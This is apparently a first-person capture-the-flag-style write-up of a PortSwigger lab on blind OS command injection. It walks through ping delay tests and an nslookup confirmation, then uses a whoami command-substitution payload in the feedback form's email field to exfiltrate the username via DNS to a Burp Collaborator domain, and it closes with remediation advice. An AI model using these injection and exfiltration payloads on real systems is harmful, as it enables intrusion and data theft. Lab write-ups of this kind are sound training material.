# PortSwigger Lab: Blind OS command injection with out-of-band data exfiltration

**Difficulty:** Practitioner
**Target:** PortSwigger Web Security Academy

## Objective

This lab contains a blind OS command injection vulnerability in the feedback function. As with the previous out-of-band lab, the application executes a shell command containing user-supplied details asynchronously, with no effect on the response and no accessible location to redirect output to. This lab goes a step further: rather than merely confirming execution with a DNS lookup, I needed to exfiltrate the actual output of the `whoami` command via DNS, encoding the result into the subdomain of a Burp Collaborator-generated domain, and then manually submit that recovered username as the solution.

![Lab overview](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/lab_overview.png)

## The Vulnerability Concept

This builds directly on the previous out-of-band confirmation technique, but adds a data-exfiltration layer. Instead of simply triggering a DNS lookup to prove execution, the injected command uses command substitution (backticks or `$()`) to embed the output of another command directly into the hostname being looked up. Since DNS queries for arbitrary subdomains of a Collaborator domain are all routed back to and logged by Burp Collaborator, whatever data is substituted into the subdomain label is effectively exfiltrated out-of-band — visible in Collaborator's interaction log even though the HTTP response itself reveals nothing.

Conceptually, the injected command resembles:

```bash
nslookup `whoami`.<collaborator-subdomain>.oastify.com
```

Here, the shell first evaluates `` `whoami` `` (command substitution), replacing it with the output of the `whoami` command (e.g., `peter-FZfDVT`), and the resulting string is used to build the hostname that `nslookup` then resolves — for example, `peter-FZfDVT.y76pza59addd3a6xg8504qhr1i79vzjo.oastify.com`. That lookup reaches Burp Collaborator's DNS infrastructure, which logs the full queried hostname, including the exfiltrated username embedded as a subdomain label.

The vulnerable backend logic conceptually resembles:

```bash
# pseudocode of the vulnerable backend logic
send_feedback_email("$name", "$email", "$subject", "$message")
# one or more of these fields is concatenated unsanitized into a shell command,
# executed asynchronously with no output ever reaching the HTTP response
```

## Step-by-Step Exploitation & Automation Workflow

### 1. Reconnaissance

I opened the lab from the dashboard, which confirmed the goal was to execute `whoami` and exfiltrate its output via a DNS query to Burp Collaborator, then manually enter the recovered username to complete the lab.

I accessed the lab and landed on the shop's homepage.

![Storefront home page listing products](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/storefront_home.png)

### 2. Inspecting the Feedback Function

I opened the **Submit feedback** page and filled it with placeholder test values to establish a baseline request.

![Feedback form filled with test values](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/feedback_form_filled.png)

### 3. Intercepting and Analyzing Traffic Interception

With Burp Suite's proxy capturing traffic, I located the baseline `POST /feedback/submit` request and its `200 OK` JSON response in the HTTP history:

```http
POST /feedback/submit HTTP/2
Host: 0aa800fe03c4457c8040b21d00820036.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

csrf=Z9BOwTsDmCrzzleaIlgmdkNAMjOUGT17&name=test&email=test%40gmail.com&subject=test&message=test
```

```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 2

{}
```

![Burp Proxy history showing the baseline POST /feedback/submit request and {} response](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/proxy_feedback_submit.png)

### 4. Identifying the Injectable Parameter

With no hint as to which field was vulnerable, I sent the request to Repeater and systematically tested a `ping` time-delay payload in each of the four user-controlled fields:

```
%26ping+-c+10+8.8.8.8+%23
```

**How the payload works:**
- `%26` decodes to `&`, acting as a shell command separator.
- `ping+-c+10+8.8.8.8` runs `ping -c 10 8.8.8.8`.
- `%23` (`#`) comments out the remainder of the original parameter value.

I tested the payload injected into `name`:

![Repeater showing the ping payload injected into the name field returning a fast 200 {} response](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/repeater_ping_name_200.png)

Then into `email`:

![Repeater showing the ping payload injected into the email field returning a fast 200 {} response](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/repeater_ping_email_200.png)

Then into `subject`:

![Repeater showing the ping payload injected into the subject field returning a fast 200 {} response](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/repeater_ping_subject_200.png)

And finally into `message`:

![Repeater showing the ping payload injected into the message field returning a fast 200 {} response](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/repeater_ping_message_200.png)

As expected for an asynchronous, blind injection, every attempt returned the fast standard `{}` response regardless of which field actually contained the vulnerability, confirming that a time-delay oracle would not help here.

### 5. Setting Up Burp Collaborator

I opened Burp Suite's **Collaborator** tab, which initially showed no interactions.

![Burp Collaborator client showing no interactions yet](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/collaborator_empty.png)

### 6. Confirming the Injection with a Basic DNS Lookup

Before attempting to exfiltrate data, I first confirmed the injection point with a simple `nslookup` payload against a generated Collaborator subdomain, injected into the `email` parameter:

```
email=test%40gmail.com%26nslookup+y76pza59addd3a6xg8504qhr1i79vzjo.oastify.com+%23&subject=test&message=test
```

![Repeater showing the basic nslookup confirmation payload](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/repeater_nslookup_exfil.png)

I enabled automatic polling in the Collaborator client to catch interactions as they arrived.

![Burp Collaborator client set to poll automatically for interactions](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/collaborator_polling.png)

I sent the payload injected into the `email` field:

```
email=test%40gmail.com%26nslookup+y76pza59addd3a6xg8504qhr1i79vzjo.oastify.com+%23&subject=test&message=test
```

![Repeater showing the complete nslookup payload sent in the email field with a 200 {} response](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/repeater_nslookup_email.png)

Switching back to Collaborator confirmed a DNS lookup had been received for the exact subdomain injected, proving the `email` parameter was indeed the vulnerable one:

```
The Collaborator server received a DNS lookup of type A for the domain name y76pza59addd3a6xg8504qhr1i79vzjo.oastify.com.
```

![Burp Collaborator client showing the received DNS lookup confirming the injection point](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/collaborator_dns_lookup.png)

### 7. Crafting the Data-Exfiltration Payload

With the injection point confirmed, I upgraded the payload to use command substitution, embedding the output of `whoami` directly into the subdomain being looked up:

```
email=test%40gmail.com%26nslookup+`whoami`.y76pza59addd3a6xg8504qhr1i79vzjo.oastify.com+%23&subject=test&message=test
```

**How the payload works:**
- `%26` (`&`) separates the original command from the injected one.
- `` `whoami` `` is evaluated first by the shell (command substitution), replacing itself with the output of the `whoami` command (the current username).
- The result is prepended as a subdomain label to the Collaborator domain, forming a hostname like `<username>.y76pza59addd3a6xg8504qhr1i79vzjo.oastify.com`.
- `nslookup` then performs a DNS resolution against that full hostname, causing the username to be transmitted to and logged by Burp Collaborator.
- `%23` (`#`) comments out the remainder of the original parameter.

![Repeater showing the whoami command-substitution payload crafted in the email field](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/repeater_whoami_exfil.png)

### 8. Execution and Verification

After sending the payload, I returned to the Collaborator client and found a new DNS interaction containing the exfiltrated username as a subdomain label:

```
The Collaborator server received a DNS lookup of type A for the domain name peter-FZfDVT.y76pza59addd3a6xg8504qhr1i79vzjo.oastify.com.
```

![Burp Collaborator client showing the DNS lookup with the exfiltrated username peter-FZfDVT embedded as a subdomain](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/collaborator_whoami_exfiltrated.png)

This confirmed successful out-of-band data exfiltration — the username `peter-FZfDVT` had been extracted entirely through the DNS channel, with no information ever appearing in the application's own HTTP responses.

Since this lab requires manually submitting the recovered value, I clicked **Submit solution** and entered the exfiltrated username into the prompt:

![Submit solution prompt with the answer peter-FZfDVT entered](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/submit_solution_prompt.png)

The application confirmed the lab as solved.

![Lab solved confirmation banner](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band%20Exfiltration/lab_solved_banner.png)

## Remediation

1. **Avoid passing user input to OS commands entirely.** Use built-in library functions or APIs for functionality like sending feedback/email notifications, rather than shelling out with user-supplied form fields.
2. **Restrict outbound network access from application servers.** Egress filtering (blocking arbitrary outbound DNS, HTTP, and SMTP connections from backend hosts except to explicitly required destinations) would prevent any out-of-band channel — confirmation or exfiltration — from ever reaching an external, attacker-controlled server.
3. **Use strict input validation, allow-lists, and parameterized execution.** Reject shell metacharacters (`&`, `|`, `;`, `#`, backticks, `$()`, etc.) in all user-supplied fields, and where a subprocess is unavoidable, pass arguments as a discrete array rather than an interpolated string so command substitution is never given special meaning.
